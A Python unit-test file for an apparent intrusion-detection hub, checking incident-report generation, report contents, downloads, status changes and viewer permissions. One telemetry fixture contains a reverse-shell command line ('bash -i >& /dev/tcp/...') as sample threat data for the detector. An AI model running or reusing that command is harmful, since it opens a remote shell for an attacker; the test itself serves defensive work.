#!/usr/bin/env python3
"""Automated incident reports: creation, content, API and RBAC."""
import os
import sys
import tempfile
import time
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent
_tmp = tempfile.mkdtemp(prefix="sentinel-incidents-")
os.environ.setdefault("SENTINEL_AGENT_KEY", "test-agent-key")
os.environ.setdefault("SENTINEL_SESSION_SECRET", "test-session-secret")
os.environ.setdefault("SENTINEL_ALLOWLIST_KEY", "test-allowlist-key")
os.environ.setdefault("SENTINEL_ADMIN_PASSWORD", "test-admin-pw")
os.environ.setdefault("SENTINEL_DB_PATH", os.path.join(_tmp, "sentinel.db"))
os.environ.setdefault("SENTINEL_DB", os.path.join(_tmp, "lineage_db.json"))
os.environ.setdefault("SENTINEL_CONFIG", str(REPO / "config" / "rules.yaml"))
os.environ.setdefault("SENTINEL_REPORTS_DIR", os.path.join(_tmp, "reports"))

sys.path.insert(0, str(REPO / "collector"))
import sentinel_hub_lineage as hub  # noqa: E402
import sentinel_incidents as incidents  # noqa: E402

AGENT = {"X-Sentinel-Key": "test-agent-key"}
ADMIN_PW = os.getenv("SENTINEL_ADMIN_PASSWORD", "test-admin-pw")


class IncidentReports(unittest.TestCase):
    def setUp(self):
        self.c = hub.app.test_client()
        r = self.c.post("/api/v1/login", json={"username": "admin", "password": ADMIN_PW})
        self.assertEqual(r.status_code, 200)
        self.h = {"X-CSRF-Token": r.get_json()["csrf"]}
        self.created = []

    def tearDown(self):
        for name in self.created:
            try:
                self.c.delete(f"/api/v1/users/{name}", headers=self.h)
            except Exception:
                pass

    def test_high_severity_telemetry_auto_generates_report(self):
        lid = 0xAB00000000000001
        rule = f"TEST-RULE-{time.time_ns()}"
        events = [
            {"type": "EXEC_LOG", "lineage_id": lid, "pid": 9001, "ppid": 1,
             "comm": "nginx", "binary": "/usr/sbin/nginx", "cmdline": "nginx",
             "severity": "INFO", "action": "LOG", "host": "inc-host-1"},
            {"type": "EXEC_THREAT", "lineage_id": lid, "pid": 9002, "ppid": 9001,
             "comm": "bash", "binary": "/bin/bash", "cmdline": "bash -i >& /dev/tcp/203.0.113.9/4444",
             "rule_id": rule, "rule_name": "Reverse shell test", "severity": "CRITICAL",
             "mitre": ["T1059.004", "T1071"], "action": "LOG", "host": "inc-host-1"},
        ]
        r = self.c.post("/api/v1/telemetry", headers=AGENT, json=events)
        self.assertEqual(r.status_code, 200)
        r = self.c.get("/api/v1/incidents")
        self.assertEqual(r.status_code, 200)
        found = [i for i in r.get_json()["incidents"]
                 if i["lineage_id"] == f"0x{lid:016X}"]
        self.assertEqual(len(found), 1, r.get_json())
        inc = found[0]
        self.assertEqual(inc["severity"], "CRITICAL")
        self.assertGreaterEqual(inc["threat_count"], 1)
        self.assertGreaterEqual(inc["event_count"], 2)
        self.assertEqual(inc["status"], "open")
        detail = self.c.get(f"/api/v1/incidents/{inc['id']}")
        self.assertEqual(detail.status_code, 200)
        md = detail.get_json()["incident"]["report_md"]
        self.assertIn("# SENTINEL Incident", md)
        self.assertIn(rule, md)
        self.assertIn("T1059.004", md)
        self.assertIn("/usr/sbin/nginx", md)
        self.assertIn("203.0.113.9", md)
        self.assertIn("Recommended actions", md)
        # file snapshot exists and download returns the same markdown
        path = os.path.join(incidents.reports_dir(), f"{inc['id']}.md")
        self.assertTrue(os.path.exists(path))
        dl = self.c.get(f"/api/v1/incidents/{inc['id']}/download")
        self.assertEqual(dl.status_code, 200)
        self.assertIn("text/markdown", dl.headers["Content-Type"])
        self.assertIn(rule, dl.get_data(as_text=True))
        # status workflow
        r = self.c.post(f"/api/v1/incidents/{inc['id']}/status", headers=self.h,
                        json={"status": "acknowledged"})
        self.assertEqual(r.status_code, 200)
        self.assertEqual(r.get_json()["incident"]["status"], "acknowledged")
        r = self.c.post(f"/api/v1/incidents/{inc['id']}/status", headers=self.h,
                        json={"status": "bogus"})
        self.assertEqual(r.status_code, 400)
        r = self.c.post(f"/api/v1/incidents/{inc['id']}/regenerate", headers=self.h)
        self.assertEqual(r.status_code, 200)

    def test_manual_report_and_rbac(self):
        lid = 0xAC00000000000001
        self.c.post("/api/v1/telemetry", headers=AGENT, json={
            "type": "EXEC_LOG", "lineage_id": lid, "pid": 123, "ppid": 1,
            "comm": "curl", "cmdline": "curl http://example.test", "host": "inc-host-2",
            "severity": "INFO", "action": "LOG"})
        r = self.c.post("/api/v1/incidents", headers=self.h,
                        json={"lineage_id": f"0x{lid:016X}", "title": "Manual test"})
        self.assertEqual(r.status_code, 201, r.get_data(as_text=True))
        inc = r.get_json()["incident"]
        self.assertEqual(inc["lineage_id"], f"0x{lid:016X}")
        detail = self.c.get(f"/api/v1/incidents/{inc['id']}").get_json()["incident"]
        self.assertIn("Manual test", detail["report_md"])
        self.assertIn("curl http://example.test", detail["report_md"])
        # viewer can read but not create/update
        ns = str(time.time_ns())[-7:]
        vname = f"incviewer_{ns}"
        r = self.c.post("/api/v1/users", headers=self.h,
                        json={"username": vname, "password": "viewer-password-1234",
                              "role": "viewer"})
        self.assertEqual(r.status_code, 201)
        self.created.append(vname)
        vc = hub.app.test_client()
        lr = vc.post("/api/v1/login", json={"username": vname,
                                            "password": "viewer-password-1234"})
        vh = {"X-CSRF-Token": lr.get_json()["csrf"]}
        self.assertEqual(vc.get("/api/v1/incidents").status_code, 200)
        self.assertEqual(vc.get(f"/api/v1/incidents/{inc['id']}").status_code, 200)
        self.assertEqual(vc.post("/api/v1/incidents", headers=vh,
                                 json={"lineage_id": f"0x{lid:016X}"}).status_code, 403)
        self.assertEqual(vc.post(f"/api/v1/incidents/{inc['id']}/status", headers=vh,
                                 json={"status": "closed"}).status_code, 403)

    def test_alert_burst_builds_one_incident_per_lineage(self):
        lid = 0xAD00000000000001
        events = [{"type": "EXEC_THREAT", "lineage_id": lid, "pid": 9000 + i,
                   "ppid": 1, "comm": "bash", "cmdline": f"bad {i}",
                   "rule_id": f"R{i}", "severity": "CRITICAL", "action": "KILL",
                   "killed": True, "host": "inc-host-3"}
                  for i in range(5)]
        r = self.c.post("/api/v1/telemetry", headers=AGENT, json=events)
        self.assertEqual(r.status_code, 200)
        found = [i for i in self.c.get("/api/v1/incidents").get_json()["incidents"]
                 if i["lineage_id"] == f"0x{lid:016X}"]
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0]["threat_count"], 5)
        self.assertEqual(found[0]["event_count"], 5)


if __name__ == "__main__":
    unittest.main(verbosity=2)
